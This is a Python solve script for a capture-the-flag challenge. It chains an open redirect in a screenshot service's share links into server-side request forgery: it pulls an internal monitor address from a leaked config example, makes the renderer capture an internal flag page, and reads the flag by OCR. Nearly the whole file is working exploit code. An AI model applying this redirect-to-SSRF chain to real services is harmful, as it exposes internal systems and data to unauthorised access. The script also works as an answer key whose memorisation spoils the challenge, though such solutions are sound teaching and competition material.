#!/usr/bin/env python3
"""Say Cheese, brooo!: screenshot service SSRF through its own open redirect -> internal control-center
-> /flag/hahah rendered in a screenshot -> OCR.

usage: python3 solve.py <instance-link>      (pip install requests; tesseract for the OCR step)"""
import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import re, shutil, subprocess, tempfile
import requests
import instance


def capture(s, base, url):
    r = s.post(f"{base}/api/captures", json={"url": url, "width": 1200, "full_page": True}, timeout=60)
    r.raise_for_status(); return r.json()


def main():
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    base = instance.base_of(sys.argv[1])
    s = requests.Session(); s.headers.update(instance.UA)
    env = s.get(f"{base}/source/Stillframe/blob/main/deploy/renderer.env.example", timeout=15).text
    internal = re.search(r"http://[a-z-]+:\d+", env).group(0)
    print(f"[+] public source mirror leaks the internal monitor: {internal}")
    first = capture(s, base, base + "/")                       # any capture we can share
    share = s.post(f"{base}/api/shares", json={"capture_id": first["id"]}, timeout=15).json()
    print(f"[+] shared capture -> {share['url']} (it accepts ?next=<anything>: open redirect)")
    # our own host is allowed, the renderer follows the redirect without re-checking it
    shot = capture(s, base, f"{base}{share['url']}?next={internal}/flag/hahah")
    png = s.get(base + shot["image"], timeout=30).content
    out = tempfile.NamedTemporaryFile(suffix=".png", delete=False); out.write(png); out.close()
    print(f"[+] screenshot of {internal}/flag/hahah saved to {out.name}")
    if not shutil.which("tesseract"):
        sys.exit("[*] open the PNG and read the flag (install tesseract for OCR)")
    text = subprocess.run(["tesseract", out.name, "-", "--psm", "6"], capture_output=True, text=True).stdout
    m = re.search(r"OVERPASS\W{0,2}\{([^}\s]+)\}", text.replace(" ", ""))   # OCR may add a stray "(" before "{"
    flag = f"OVERPASS{{{m.group(1)}}}" if m else None
    print(f"[+] flag (OCR, check against the PNG): {flag}" if flag else f"[*] OCR text: {text.strip()[:200]}")


if __name__ == "__main__":
    main()
